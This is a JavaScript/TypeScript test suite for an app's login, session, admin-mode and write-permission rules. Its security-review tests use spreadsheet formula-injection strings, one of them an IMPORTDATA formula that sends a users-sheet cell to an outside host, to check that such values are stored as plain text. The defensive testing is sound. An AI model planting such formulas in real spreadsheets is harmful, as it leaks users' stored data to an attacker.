// Testes das regras de login, sessão e permissões (backend/acesso_nucleo.js) — ESPECIFICACAO.md, seções 3 e 4.
import { createHash, randomBytes } from 'node:crypto';
import { createRequire } from 'node:module';
import { beforeEach, describe, expect, it } from 'vitest';
import { camposEditaveis } from '../dominio/acesso';

const require = createRequire(import.meta.url);
const acesso = require('../../../backend/acesso_nucleo.js');
const nucleo = require('../../../backend/nucleo.js');
const { fichaVazia } = require('../../../backend/fichas_nucleo.js');

function tabela() {
  const linhas: string[][] = [];
  return { linhas: () => linhas, atualizar: (i: number, v: string[]) => (linhas[i] = v), anexar: (v: string[]) => linhas.push(v) };
}

let ctx: any;
let auditoria: string[][];

function relogio(iso: string) {
  ctx.agora = new Date(iso).toISOString();
  ctx.hoje = iso.slice(0, 10);
}

beforeEach(() => {
  auditoria = [];
  ctx = {
    usuarios: tabela(),
    sessoes: tabela(),
    auditar: (l: string[]) => auditoria.push(l),
    cripto: {
      sha256: (t: string) => createHash('sha256').update(t, 'utf8').digest('hex'),
      aleatorioHex: (n: number) => randomBytes(n).toString('hex').slice(0, n),
    },
  };
  relogio('2026-11-27T12:00:00Z');
});

const SENHA_ADMIN = 'cofre forte 99';

/**
 * Na primeira vez: cria o admin, troca a provisória e cria a senha de administrador.
 * Sempre: abre uma sessão nova, liga o modo administrador e devolve a sessão.
 */
function adminPronto() {
  if (!ctx.usuarios.linhas().length) {
    const { senha } = acesso.prepararAdministrador(ctx, 'chefe@unilab.edu.br', 'Chefe');
    const l = acesso.entrar(ctx, 'chefe', senha);
    acesso.trocarSenha(ctx, acesso.validarSessao(ctx, l.token, true), '', 'girassol azul');
    acesso.definirSenhaAdmin(ctx, acesso.validarSessao(ctx, l.token, true), 'girassol azul', '', SENHA_ADMIN);
  }
  const token = acesso.entrar(ctx, 'chefe', 'girassol azul').token;
  acesso.entrarModoAdmin(ctx, acesso.validarSessao(ctx, token, true), SENHA_ADMIN);
  return { token, sessao: acesso.validarSessao(ctx, token, true) };
}

/** O administrador com o modo administrador ligado. */
const adminComModo = () => adminPronto().sessao.usuario;

function criar(dados: object) {
  const { sessao } = adminPronto();
  return acesso.salvarUsuario(ctx, sessao.usuario, { nivel: 'servidor', areas: [], ...dados });
}

describe('senha', () => {
  it('recusa curtas, óbvias, sequências e com o nome', () => {
    expect(acesso.problemaDaSenha('abc', 'fulano', 'Fulano')).toMatch(/8 caracteres/);
    for (const s of ['12345678', 'unilab2026', 'senha123', 'aaaaaaaa', 'password1', 'NOVA-123456']) {
      expect(acesso.problemaDaSenha(s, 'fulano', 'Fulano de Tal'), s).not.toBe('');
    }
    expect(acesso.problemaDaSenha('fulano.cca1', 'fulano', '')).toMatch(/usuário/);
    expect(acesso.problemaDaSenha('ana maria12', 'am', 'Ana Maria')).toMatch(/nome/);
    expect(acesso.problemaDaSenha('girassol azul', 'fulano', 'Fulano')).toBe('');
  });

  it('a provisória é sorteada (NOVA-######) e a planilha nunca guarda a senha', () => {
    const r = acesso.prepararAdministrador(ctx, 'chefe', 'Chefe');
    expect(r.senha).toMatch(/^NOVA-\d{6}$/);
    expect(JSON.stringify(ctx.usuarios.linhas())).not.toContain(r.senha);
    expect(acesso.gerarProvisoria(ctx.cripto)).not.toBe(acesso.gerarProvisoria(ctx.cripto));
  });

  it('o mesmo texto com sal diferente gera impressões diferentes', () => {
    expect(acesso.hashSenha(ctx.cripto, 'x', 'a')).not.toBe(acesso.hashSenha(ctx.cripto, 'x', 'b'));
  });
});

describe('login', () => {
  it('provisória: entra uma única vez e só pode trocar a senha', () => {
    const { senha } = acesso.prepararAdministrador(ctx, 'chefe', 'Chefe');
    const l = acesso.entrar(ctx, 'Chefe@unilab.edu.br', senha);
    expect(l.ok).toBe(true);
    expect(l.trocar_senha).toBe(true);
    expect(acesso.validarSessao(ctx, l.token, true).trocar_senha).toBe(true);
    // segundo uso da mesma provisória
    expect(acesso.entrar(ctx, 'chefe', senha).erro).toMatch(/já foi usada/);
  });

  it('provisória vence em 48 horas', () => {
    const { senha } = acesso.prepararAdministrador(ctx, 'chefe', 'Chefe');
    relogio('2026-11-29T12:00:01Z');
    expect(acesso.entrar(ctx, 'chefe', senha).erro).toMatch(/expirou/);
  });

  it('erro não revela se o usuário existe', () => {
    adminPronto();
    expect(acesso.entrar(ctx, 'ninguem', 'qualquer coisa').erro).toBe(acesso.entrar(ctx, 'chefe', 'errada!!').erro);
  });

  it('5 erros seguidos bloqueiam por 15 minutos (mesmo com a senha certa)', () => {
    adminPronto();
    for (let i = 0; i < 4; i++) expect(acesso.entrar(ctx, 'chefe', 'errada!!').codigo).toBe(401);
    expect(acesso.entrar(ctx, 'chefe', 'errada!!').erro).toMatch(/bloqueada/);
    expect(acesso.entrar(ctx, 'chefe', 'girassol azul').erro).toMatch(/bloqueada/);
    relogio('2026-11-27T12:15:01Z');
    expect(acesso.entrar(ctx, 'chefe', 'girassol azul').ok).toBe(true);
  });

  it('acerto zera a contagem de erros', () => {
    adminPronto();
    for (let i = 0; i < 4; i++) acesso.entrar(ctx, 'chefe', 'errada!!');
    acesso.entrar(ctx, 'chefe', 'girassol azul');
    for (let i = 0; i < 4; i++) acesso.entrar(ctx, 'chefe', 'errada!!');
    expect(acesso.entrar(ctx, 'chefe', 'girassol azul').ok).toBe(true);
  });

  it('a auditoria nunca registra senhas', () => {
    const { senha } = acesso.prepararAdministrador(ctx, 'chefe', 'Chefe');
    acesso.entrar(ctx, 'chefe', senha);
    acesso.entrar(ctx, 'chefe', 'tentativa secreta');
    const texto = JSON.stringify(auditoria);
    expect(texto).not.toContain(senha);
    expect(texto).not.toContain('tentativa secreta');
  });
});

describe('sessão', () => {
  it('termina no fim do dia', () => {
    const { token } = adminPronto();
    relogio('2026-11-28T08:00:00Z');
    expect(acesso.validarSessao(ctx, token, true).erro).toMatch(/fim de cada dia/);
  });

  it('termina após 2 horas sem uso — sincronização automática não conta como uso', () => {
    const { token } = adminPronto();
    relogio('2026-11-27T13:30:00Z');
    expect(acesso.validarSessao(ctx, token, false).ok).toBe(true); // em segundo plano
    relogio('2026-11-27T14:00:01Z');
    expect(acesso.validarSessao(ctx, token, false).erro).toMatch(/2 horas/);
  });

  it('uso renova o prazo de 2 horas', () => {
    const { token } = adminPronto();
    relogio('2026-11-27T13:30:00Z');
    acesso.validarSessao(ctx, token, true);
    relogio('2026-11-27T15:00:00Z');
    expect(acesso.validarSessao(ctx, token, false).ok).toBe(true);
  });

  it('Sair encerra a sessão; código inventado não vale', () => {
    const { token, sessao } = adminPronto();
    acesso.sair(ctx, sessao);
    expect(acesso.validarSessao(ctx, token, true).ok).toBe(false);
    expect(acesso.validarSessao(ctx, 'abc', true).ok).toBe(false);
  });

  it('a planilha guarda só o hash do código de sessão', () => {
    const { token } = adminPronto();
    expect(JSON.stringify(ctx.sessoes.linhas())).not.toContain(token);
  });

  it('trocar a senha derruba as outras sessões, mas não a atual', () => {
    const { token, sessao } = adminPronto();
    const outra = acesso.entrar(ctx, 'chefe', 'girassol azul').token;
    expect(acesso.trocarSenha(ctx, sessao, 'errada', 'outra senha boa').erro).toMatch(/atual está incorreta/);
    expect(acesso.trocarSenha(ctx, sessao, 'girassol azul', 'outra senha boa').ok).toBe(true);
    expect(acesso.validarSessao(ctx, token, true).ok).toBe(true);
    expect(acesso.validarSessao(ctx, outra, true).ok).toBe(false);
  });
});

describe('gestão de usuários', () => {
  it('o administrador cria um usuário com provisória; o novo entra e troca a senha', () => {
    const r = criar({ nome: 'Maria Souza', login: 'maria.souza@unilab.edu.br', areas: ['DAPC', 'DILIC', 'XYZ'] });
    expect(r.ok).toBe(true);
    expect(r.usuario.login).toBe('maria.souza');
    expect(r.usuario.areas).toEqual(['DAPC', 'DILIC']);
    expect(r.usuario.senha_pendente).toBe(true);
    const l = acesso.entrar(ctx, 'maria.souza', r.senha_provisoria);
    const s = acesso.validarSessao(ctx, l.token, true);
    expect(acesso.trocarSenha(ctx, s, '', 'jardim florido').ok).toBe(true);
    expect(acesso.entrar(ctx, 'maria.souza', 'jardim florido').trocar_senha).toBe(false);
  });

  it('não aceita usuário repetido nem um segundo administrador', () => {
    criar({ nome: 'Maria', login: 'maria' });
    const admin = adminComModo();
    expect(acesso.salvarUsuario(ctx, admin, { nome: 'Outra Maria', login: 'MARIA', nivel: 'servidor', areas: [] }).erro).toMatch(/Já existe/);
    expect(acesso.salvarUsuario(ctx, admin, { nome: 'Fulano', login: 'fulano', nivel: 'administrador', areas: [] }).erro).toMatch(/um administrador/);
  });

  it('só o administrador gerencia; a Coordenação só encerra sessões', () => {
    const coord = criar({ nome: 'Coord Geral', login: 'coord', nivel: 'coordenacao' }).usuario;
    const serv = criar({ nome: 'Servidor Um', login: 'serv1' }).usuario;
    expect(acesso.salvarUsuario(ctx, coord, { nome: 'X Y Z', login: 'xyz', nivel: 'servidor', areas: [] }).codigo).toBe(403);
    expect(acesso.resetarSenha(ctx, coord, serv.id).codigo).toBe(403);
    expect(acesso.encerrarSessoesDe(ctx, coord, serv.id).ok).toBe(true);
    expect(acesso.listarUsuarios(ctx, { ...serv }).codigo).toBe(403);
  });

  it('ninguém altera o administrador principal; ele não se desativa', () => {
    const coord = criar({ nome: 'Coord Geral', login: 'coord', nivel: 'coordenacao' }).usuario;
    const admin = adminComModo();
    expect(acesso.encerrarSessoesDe(ctx, coord, admin.id).erro).toMatch(/administrador principal/);
    expect(acesso.salvarUsuario(ctx, admin, { ...admin, ativo: false }).ok).toBe(true); // ignora a desativação
    expect(acesso.entrar(ctx, 'chefe', 'girassol azul').ok).toBe(true);
    expect(acesso.resetarSenha(ctx, admin, admin.id).erro).toMatch(/editor/);
  });

  it('desativar ou resetar derruba as sessões do usuário', () => {
    const r = criar({ nome: 'Servidor Um', login: 'serv1' });
    const admin = adminComModo();
    const l = acesso.entrar(ctx, 'serv1', r.senha_provisoria);
    acesso.trocarSenha(ctx, acesso.validarSessao(ctx, l.token, true), '', 'jardim florido');
    relogio('2026-11-27T12:00:01Z');
    const reset = acesso.resetarSenha(ctx, admin, r.usuario.id);
    expect(reset.senha_provisoria).toMatch(/^NOVA-/);
    relogio('2026-11-27T12:00:02Z');
    expect(acesso.validarSessao(ctx, l.token, true).ok).toBe(false);
    expect(acesso.entrar(ctx, 'serv1', 'jardim florido').ok).toBe(false);
    const l2 = acesso.entrar(ctx, 'serv1', reset.senha_provisoria);
    expect(l2.ok).toBe(true);
    relogio('2026-11-27T12:00:03Z');
    acesso.salvarUsuario(ctx, admin, { ...r.usuario, ativo: false });
    expect(acesso.validarSessao(ctx, l2.token, true).erro).toMatch(/desativado/);
  });

  it('recuperação pelo editor gera nova provisória para o mesmo administrador', () => {
    adminPronto();
    const r = acesso.prepararAdministrador(ctx, 'outro', 'Outro');
    expect(r.login).toBe('chefe');
    expect(acesso.entrar(ctx, 'chefe', r.senha).trocar_senha).toBe(true);
    expect(ctx.usuarios.linhas().filter((l: string[]) => l[0])).toHaveLength(1);
  });
});

describe('modo administrador (2B)', () => {
  /** Admin com senha comum trocada, SEM senha de administrador. */
  function adminSemSenhaAdmin() {
    const { senha } = acesso.prepararAdministrador(ctx, 'chefe', 'Chefe');
    const l = acesso.entrar(ctx, 'chefe', senha);
    acesso.trocarSenha(ctx, acesso.validarSessao(ctx, l.token, true), '', 'girassol azul');
    return l.token;
  }

  it('fora do modo, o administrador age como Coordenação: não gerencia usuários', () => {
    const token = adminSemSenhaAdmin();
    const s = acesso.validarSessao(ctx, token, true);
    expect(s.usuario.poderes).toMatchObject({ coordena: true, gerencia: false });
    expect(acesso.salvarUsuario(ctx, s.usuario, { nome: 'Maria', login: 'maria', nivel: 'servidor', areas: [] }).codigo).toBe(403);
    expect(acesso.listarUsuarios(ctx, s.usuario).ok).toBe(true);
  });

  it('a senha de administrador é criada com a senha do dia a dia e precisa ser diferente dela', () => {
    const token = adminSemSenhaAdmin();
    const s = () => acesso.validarSessao(ctx, token, true);
    expect(acesso.entrarModoAdmin(ctx, s(), 'qualquer').erro).toMatch(/Crie a senha/);
    expect(acesso.definirSenhaAdmin(ctx, s(), 'errada', '', SENHA_ADMIN).erro).toMatch(/dia a dia está incorreta/);
    expect(acesso.definirSenhaAdmin(ctx, s(), 'girassol azul', '', 'girassol azul').erro).toMatch(/diferente/);
    expect(acesso.definirSenhaAdmin(ctx, s(), 'girassol azul', '', SENHA_ADMIN).ok).toBe(true);
    // trocar exige a senha de administrador atual
    expect(acesso.definirSenhaAdmin(ctx, s(), 'girassol azul', 'errada', 'outro cofre 77').erro).toMatch(/administrador atual/);
    expect(acesso.definirSenhaAdmin(ctx, s(), '', SENHA_ADMIN, 'outro cofre 77').ok).toBe(true);
    expect(JSON.stringify(ctx.usuarios.linhas())).not.toContain('outro cofre 77');
  });

  it('liga por 15 minutos e desliga sozinho; "Voltar ao normal" desliga na hora', () => {
    const { token } = adminPronto();
    expect(acesso.validarSessao(ctx, token, true).usuario.poderes.gerencia).toBe(true);
    relogio('2026-11-27T12:15:01Z');
    expect(acesso.validarSessao(ctx, token, true).usuario.poderes.gerencia).toBe(false);
    acesso.entrarModoAdmin(ctx, acesso.validarSessao(ctx, token, true), SENHA_ADMIN);
    acesso.sairModoAdmin(ctx, acesso.validarSessao(ctx, token, true));
    expect(acesso.validarSessao(ctx, token, true).usuario.poderes.gerencia).toBe(false);
  });

  it('vale só para a sessão em que foi ligado', () => {
    adminPronto();
    const outra = acesso.entrar(ctx, 'chefe', 'girassol azul').token;
    expect(acesso.validarSessao(ctx, outra, true).usuario.poderes.gerencia).toBe(false);
  });

  it('3 erros bloqueiam o modo administrador por 1 hora (o login continua funcionando)', () => {
    const { token } = adminPronto();
    acesso.sairModoAdmin(ctx, acesso.validarSessao(ctx, token, true));
    const tentar = (senha: string) => acesso.entrarModoAdmin(ctx, acesso.validarSessao(ctx, token, true), senha);
    expect(tentar('errada 1').codigo).toBe(400);
    expect(tentar('errada 2').codigo).toBe(400);
    expect(tentar('errada 3').erro).toMatch(/bloqueado por 1 hora/);
    expect(tentar(SENHA_ADMIN).erro).toMatch(/bloqueado/);
    expect(acesso.entrar(ctx, 'chefe', 'girassol azul').ok).toBe(true);
    relogio('2026-11-27T13:00:01Z');
    expect(tentar(SENHA_ADMIN).ok).toBe(true);
  });

  it('cada uso fica na auditoria', () => {
    adminPronto();
    expect(auditoria.map((l) => l[2])).toContain('modo_admin_ligado');
    expect(JSON.stringify(auditoria)).not.toContain(SENHA_ADMIN);
  });
});

describe('funções temporárias (2B)', () => {
  it('coordenador substituto edita tudo enquanto a função vale; sem data, até ser desligado', () => {
    const serv = criar({ nome: 'Servidor Um', login: 'serv1', areas: ['DAPC'] }).usuario;
    const coord = criar({ nome: 'Coord Geral', login: 'coord', nivel: 'coordenacao' }).usuario;
    expect(acesso.definirSubstituto(ctx, serv, serv.id, '').codigo).toBe(403); // servidor não define
    expect(acesso.definirSubstituto(ctx, coord, serv.id, '2026-11-30').ok).toBe(true);
    const u = () => acesso.listarUsuarios(ctx, coord).usuarios.find((x: { id: string }) => x.id === serv.id);
    expect(u().poderes.coordena).toBe(true);
    expect(acesso.camposPermitidos(u(), 'fichas')).toBe('*');
    relogio('2026-12-01T12:00:00Z');
    expect(u().poderes.coordena).toBe(false);
    expect(acesso.camposPermitidos(u(), 'fichas')).toEqual(['valor_pesquisa', 'numero_dfd']);
    acesso.definirSubstituto(ctx, coord, serv.id, '');
    expect(u().substituto_ate).toBe(acesso.SEM_PRAZO);
    expect(u().poderes.coordena).toBe(true);
    acesso.definirSubstituto(ctx, coord, '', '');
    expect(u().poderes.coordena).toBe(false);
  });

  it('um substituto por vez; data no passado é recusada', () => {
    const a = criar({ nome: 'Servidor Um', login: 'serv1' }).usuario;
    const b = criar({ nome: 'Servidor Dois', login: 'serv2' }).usuario;
    const admin = adminComModo();
    expect(acesso.definirSubstituto(ctx, admin, a.id, '2026-11-01').erro).toMatch(/hoje ou depois/);
    acesso.definirSubstituto(ctx, admin, a.id, '');
    const lista = acesso.definirSubstituto(ctx, admin, b.id, '').usuarios;
    expect(lista.filter((u: { substituto_ate: string }) => u.substituto_ate).map((u: { login: string }) => u.login)).toEqual(['serv2']);
  });

  it('delegação: só o administrador com o modo ligado; data obrigatória; o delegado gerencia sem senha extra', () => {
    const serv = criar({ nome: 'Servidor Um', login: 'serv1' }).usuario;
    const coord = criar({ nome: 'Coord Geral', login: 'coord', nivel: 'coordenacao' }).usuario;
    const admin = adminComModo();
    expect(acesso.delegarAdministrador(ctx, coord, serv.id, '2026-12-10').codigo).toBe(403);
    expect(acesso.delegarAdministrador(ctx, admin, serv.id, '').erro).toMatch(/data de término/);
    expect(acesso.delegarAdministrador(ctx, admin, serv.id, '2026-12-10').ok).toBe(true);
    // o delegado entra e já gerencia
    const r = acesso.resetarSenha(ctx, admin, serv.id);
    expect(r.codigo).toBe(403); // ninguém altera quem está com a delegação
  });

  it('o delegado cadastra usuários, mas não altera o administrador nem delega de novo; vence na data', () => {
    const serv = criar({ nome: 'Servidor Um', login: 'serv1' });
    const tokenServ = acesso.entrar(ctx, 'serv1', serv.senha_provisoria).token;
    acesso.trocarSenha(ctx, acesso.validarSessao(ctx, tokenServ, true), '', 'jardim florido');
    const admin = adminComModo();
    acesso.delegarAdministrador(ctx, admin, serv.usuario.id, '2026-11-28');
    const delegado = () => acesso.validarSessao(ctx, tokenServ, true).usuario;
    expect(delegado().poderes).toMatchObject({ gerencia: true, delegado: true });
    expect(acesso.salvarUsuario(ctx, delegado(), { nome: 'Nova Pessoa', login: 'nova.pessoa', nivel: 'servidor', areas: [] }).ok).toBe(true);
    expect(acesso.encerrarSessoesDe(ctx, delegado(), admin.id).codigo).toBe(403);
    expect(acesso.delegarAdministrador(ctx, delegado(), '', '').codigo).toBe(403);
    relogio('2026-11-29T08:00:00Z');
    const t2 = acesso.entrar(ctx, 'serv1', 'jardim florido').token;
    expect(acesso.validarSessao(ctx, t2, true).usuario.poderes.gerencia).toBe(false);
  });

  it('desativar alguém desliga as funções temporárias dele', () => {
    const serv = criar({ nome: 'Servidor Um', login: 'serv1' }).usuario;
    const admin = adminComModo();
    acesso.definirSubstituto(ctx, admin, serv.id, '');
    acesso.salvarUsuario(ctx, admin, { ...serv, ativo: false });
    const u = acesso.listarUsuarios(ctx, admin).usuarios.find((x: { id: string }) => x.id === serv.id);
    expect(u.substituto_ate).toBe('');
  });
});

describe('auditoria e "Ver como…" (2B)', () => {
  it('a auditoria só aparece com o modo administrador ligado, do mais novo para o mais antigo', () => {
    ctx.lerAuditoria = () => auditoria;
    const { token } = adminPronto();
    const r = acesso.listarAuditoria(ctx, acesso.validarSessao(ctx, token, true).usuario);
    expect(r.ok).toBe(true);
    expect(r.registros[0].acao).toBe('modo_admin_ligado');
    acesso.sairModoAdmin(ctx, acesso.validarSessao(ctx, token, true));
    expect(acesso.listarAuditoria(ctx, acesso.validarSessao(ctx, token, true).usuario).codigo).toBe(403);
  });

  it('"Ver como…" exige o modo administrador e fica registrado', () => {
    const serv = criar({ nome: 'Servidor Um', login: 'serv1', areas: ['DAPC'] }).usuario;
    const admin = adminComModo();
    const r = acesso.registrarVerComo(ctx, admin, serv.id);
    expect(r.usuario.areas).toEqual(['DAPC']);
    expect(auditoria.some((l) => l[2] === 'ver_como' && l[3] === 'serv1')).toBe(true);
  });
});

describe('revisão de segurança', () => {
  it('textos que a planilha leria como fórmula são gravados como texto e lidos de volta iguais', () => {
    const perigosos = ['=IMPORTDATA("https://x/?"&Usuarios!H2)', '+1', '-cmd', '@SUM(A1)', '	=1'];
    const gravadas = nucleo.linhasSeguras([[...perigosos, 'normal', '12,50', '']]);
    for (const c of gravadas[0].slice(0, perigosos.length)) expect(c.startsWith("'")).toBe(true);
    expect(gravadas[0].slice(perigosos.length)).toEqual(['normal', '12,50', '']);
    // a planilha pode devolver com ou sem o apóstrofo: nos dois casos o valor volta igual
    expect(nucleo.linhasLidas(gravadas)[0].slice(0, perigosos.length)).toEqual(perigosos);
    expect(nucleo.linhasLidas([perigosos])[0]).toEqual(perigosos);
    expect(nucleo.celulaLida("'texto com apóstrofo")).toBe("'texto com apóstrofo");
  });

  it('o login digitado como fórmula vira texto na auditoria', () => {
    adminPronto();
    acesso.entrar(ctx, '=IMPORTDATA("https://x")', 'qualquer');
    const linha = nucleo.linhasSeguras(auditoria.filter((l) => l[2] === 'login_recusado'))[0];
    expect(linha[1].startsWith("'=")).toBe(true);
  });

  it('trocar senha: 5 erros na senha atual bloqueiam a conta e encerram a sessão', () => {
    const { token } = adminPronto();
    const s = () => acesso.validarSessao(ctx, token, true);
    for (let i = 0; i < 4; i++) expect(acesso.trocarSenha(ctx, s(), 'errada ' + i, 'outra senha boa').codigo).toBe(400);
    expect(acesso.trocarSenha(ctx, s(), 'errada 5', 'outra senha boa').erro).toMatch(/bloqueada/);
    expect(acesso.validarSessao(ctx, token, true).ok).toBe(false);
    expect(acesso.entrar(ctx, 'chefe', 'girassol azul').erro).toMatch(/bloqueada/);
  });

  it('senha de administrador: tentar a atual pela troca também conta no limite de 3', () => {
    const { token } = adminPronto();
    const s = () => acesso.validarSessao(ctx, token, true);
    acesso.definirSenhaAdmin(ctx, s(), '', 'errada 1', 'nova senha forte');
    acesso.definirSenhaAdmin(ctx, s(), '', 'errada 2', 'nova senha forte');
    expect(acesso.definirSenhaAdmin(ctx, s(), '', 'errada 3', 'nova senha forte').erro).toMatch(/bloqueado por 1 hora/);
    expect(acesso.definirSenhaAdmin(ctx, s(), '', SENHA_ADMIN, 'nova senha forte').codigo).toBe(423);
    acesso.sairModoAdmin(ctx, s());
    expect(acesso.entrarModoAdmin(ctx, s(), SENHA_ADMIN).erro).toMatch(/bloqueado/);
  });

  it('a senha do dia a dia não pode virar igual à de administrador', () => {
    const { token } = adminPronto();
    expect(acesso.trocarSenha(ctx, acesso.validarSessao(ctx, token, true), 'girassol azul', SENHA_ADMIN).erro).toMatch(/diferente da senha de administrador/);
  });

  it('a recuperação pelo editor apaga também a senha de administrador', () => {
    adminPronto();
    const { senha } = acesso.prepararAdministrador(ctx, 'chefe', 'Chefe');
    const l = acesso.entrar(ctx, 'chefe', senha);
    acesso.trocarSenha(ctx, acesso.validarSessao(ctx, l.token, true), '', 'jardim novo 7');
    const s = acesso.validarSessao(ctx, l.token, true);
    expect(s.usuario.admin_hash).toBe('');
    expect(acesso.entrarModoAdmin(ctx, s, SENHA_ADMIN).erro).toMatch(/Crie a senha/);
  });

  it('lote de sincronização grande demais é recusado', () => {
    const tabelas = Object.fromEntries(Object.keys(nucleo.ESQUEMA).map((e) => [e, nucleo.tabelaEmMemoria()]));
    const ops = Array.from({ length: 201 }, (_, i) => ({ id: 'o' + i, entidade: 'itens', registro_id: 'r' + i, operacao: 'criar', payload: { id: 'r' + i } }));
    expect(nucleo.processar(tabelas, { acao: 'sincronizar', operacoes: ops }, 'T').codigo).toBe(400);
  });
});

describe('permissões de gravação', () => {
  const ficha = (mudancas: object) => ({ ...fichaVazia('c1', 2026), criado_em: 'T1', atualizado_em: 'T1', ...mudancas });
  const op = (payload: object) => ({ id: 'op1', entidade: 'fichas', registro_id: 'c1', operacao: 'alterar', payload });
  let tabelas: Record<string, any>;
  beforeEach(() => {
    tabelas = Object.fromEntries(Object.keys(nucleo.ESQUEMA).map((e) => [e, nucleo.tabelaEmMemoria()]));
  });
  const vazio = (entidade: string, novo: any) => (entidade === 'fichas' ? fichaVazia(novo.id, novo.ano) : null);
  const enviar = (u: object, payload: object, quando = 'S1') =>
    nucleo.aplicarOperacoes(tabelas, [op(payload)], quando, acesso.filtroDePermissao(u, vazio)).resultados[0];
  const gravada = () => nucleo.linhaParaRegistro('fichas', tabelas.fichas.linhas()[0]);

  it('a Coordenação grava tudo', () => {
    expect(enviar({ nivel: 'coordenacao', areas: [] }, ficha({ prioridade: 2, valor_pesquisa: 10 })).ok).toBe(true);
    expect(gravada().prioridade).toBe(2);
  });

  it('a DAPC grava só o valor de pesquisa (o resto que vier é ignorado e o aparelho é corrigido)', () => {
    enviar({ nivel: 'coordenacao', areas: [] }, ficha({ prioridade: 2, status: '1 - Planejamento' }));
    const r = enviar({ nivel: 'servidor', areas: ['DAPC'] }, ficha({ prioridade: 5, valor_pesquisa: 1234.5, valor_homologado: 9, atualizado_em: 'T2' }), 'S2');
    expect(r.ok).toBe(true);
    expect(gravada()).toMatchObject({ prioridade: 2, status: '1 - Planejamento', valor_pesquisa: 1234.5, valor_homologado: 0 });
    expect(r.ajustado).toMatchObject({ prioridade: 2, valor_pesquisa: 1234.5 });
  });

  it('a DAPC grava o Nº do DFD; DILIC não', () => {
    enviar({ nivel: 'coordenacao', areas: [] }, ficha({ prioridade: 2 }));
    expect(enviar({ nivel: 'servidor', areas: ['DAPC'] }, ficha({ numero_dfd: '37/2026', atualizado_em: 'T2' }), 'S2').ok).toBe(true);
    expect(gravada()).toMatchObject({ prioridade: 2, numero_dfd: '37/2026' });
    enviar({ nivel: 'servidor', areas: ['DILIC'] }, ficha({ prioridade: 2, numero_dfd: '1/2026', atualizado_em: 'T3' }), 'S3');
    expect(gravada().numero_dfd).toBe('37/2026');
  });

  it('DILIC e SAD gravam só o valor homologado, mesmo em demanda ainda sem ficha', () => {
    const r = enviar({ nivel: 'chefe', areas: ['SAD'] }, ficha({ prioridade: 1, valor_homologado: 77 }));
    expect(r.ok).toBe(true);
    expect(gravada()).toMatchObject({ prioridade: 0, status: '0 - Sem processo', valor_homologado: 77 });
  });

  it('achado B: quem edita só alguns campos não manda a data — vale a hora do servidor', () => {
    const comHora = (u: object, payload: object, quando: string) =>
      nucleo.aplicarOperacoes(tabelas, [op(payload)], quando, acesso.filtroDePermissao(u, vazio, null, null, quando)).resultados[0];
    comHora({ nivel: 'coordenacao', areas: [] }, ficha({ prioridade: 2, atualizado_em: 'S1' }), 'S1');
    // A DAPC manda uma data no futuro: o servidor troca pela hora dele
    const r = comHora({ nivel: 'servidor', areas: ['DAPC'] }, ficha({ prioridade: 2, valor_pesquisa: 5, atualizado_em: '2099-01-01' }), 'S2');
    expect(r.ok).toBe(true);
    expect(gravada().atualizado_em).toBe('S2');
    expect(r.ajustado).toMatchObject({ atualizado_em: 'S2' });
    // A Coordenação continua conseguindo alterar a ficha depois
    expect(comHora({ nivel: 'coordenacao', areas: [] }, ficha({ prioridade: 4, valor_pesquisa: 5, atualizado_em: 'S3' }), 'S3').ignorado).toBeFalsy();
    expect(gravada().prioridade).toBe(4);
  });

  it('achado B: valores e Nº do DFD conferidos para quem edita só alguns campos', () => {
    enviar({ nivel: 'coordenacao', areas: [] }, ficha({ prioridade: 2 }));
    const dapc = { nivel: 'servidor', areas: ['DAPC'] };
    expect(enviar(dapc, ficha({ valor_pesquisa: 'mil' as never, atualizado_em: 'T2' }), 'S2').ok).toBe(false);
    expect(enviar(dapc, ficha({ valor_pesquisa: -1, atualizado_em: 'T2' }), 'S2').ok).toBe(false);
    expect(enviar(dapc, ficha({ valor_pesquisa: 2e12, atualizado_em: 'T2' }), 'S2').ok).toBe(false);
    expect(enviar(dapc, ficha({ numero_dfd: 'abc', atualizado_em: 'T2' }), 'S2').ok).toBe(false);
    expect(enviar(dapc, ficha({ numero_dfd: '37/2026', valor_pesquisa: 0, atualizado_em: 'T2' }), 'S2').ok).toBe(true);
    expect(enviar({ nivel: 'chefe', areas: ['DILIC'] }, ficha({ valor_homologado: 'x' as never, atualizado_em: 'T3' }), 'S3').ok).toBe(false);
    expect(gravada()).toMatchObject({ prioridade: 2, numero_dfd: '37/2026', valor_homologado: 0 });
  });

  it('quem não tem fase recebe a recusa e a versão do servidor', () => {
    enviar({ nivel: 'coordenacao', areas: [] }, ficha({ prioridade: 2 }));
    const r = enviar({ nivel: 'servidor', areas: ['CCA'] }, ficha({ prioridade: 5, atualizado_em: 'T2' }), 'S2');
    expect(r.ok).toBe(false);
    expect(r.negado).toBe(true);
    expect(r.atual.prioridade).toBe(2);
    expect(gravada().prioridade).toBe(2);
  });

  it('a tabela de permissões do app é a mesma do servidor', () => {
    const perfis = [
      { nivel: 'administrador', areas: [] }, { nivel: 'coordenacao', areas: [] }, { nivel: 'chefe', areas: ['DILIC'] },
      { nivel: 'servidor', areas: ['DAPC'] }, { nivel: 'servidor', areas: ['SAD', 'DAPC'] }, { nivel: 'servidor', areas: ['CCA', 'DCCA'] },
    ];
    perfis.push({ nivel: 'servidor', areas: ['DAPC'], poderes: { coordena: true } } as never); // substituto em exercício
    perfis.push({ nivel: 'coordenacao', areas: [], poderes: { coordena: false } } as never);
    for (const p of perfis) for (const e of ['fichas', 'itens']) {
      expect(camposEditaveis(p as never, e as never), `${p.nivel} ${p.areas} ${e}`).toEqual(acesso.camposPermitidos(p, e));
    }
  });
});

describe('modo administrador sempre ligado (temporário, 07/12/2026)', () => {
  it('com a chave ligada, o Administrador gerencia sem a senha separada; os outros não mudam', () => {
    const { senha } = acesso.prepararAdministrador(ctx, 'chefe@unilab.edu.br', 'Chefe');
    const token = acesso.entrar(ctx, 'chefe', senha).token;
    expect(acesso.validarSessao(ctx, token, true).usuario.poderes.gerencia).toBe(false); // regra de sempre
    ctx.adminSempreLigado = true;
    const s = acesso.validarSessao(ctx, token, true);
    expect(s.usuario.poderes).toMatchObject({ gerencia: true, modo_admin_sempre: true, modo_admin_ate: '' });
    const r = acesso.salvarUsuario(ctx, s.usuario, { nome: 'Maria', login: 'maria', nivel: 'servidor', areas: ['CCA'] });
    expect(r.ok).toBe(true);
    const maria = acesso.validarSessao(ctx, acesso.entrar(ctx, 'maria', r.senha_provisoria).token, true).usuario;
    expect(maria.poderes).toMatchObject({ gerencia: false, modo_admin_sempre: false });
  });
});
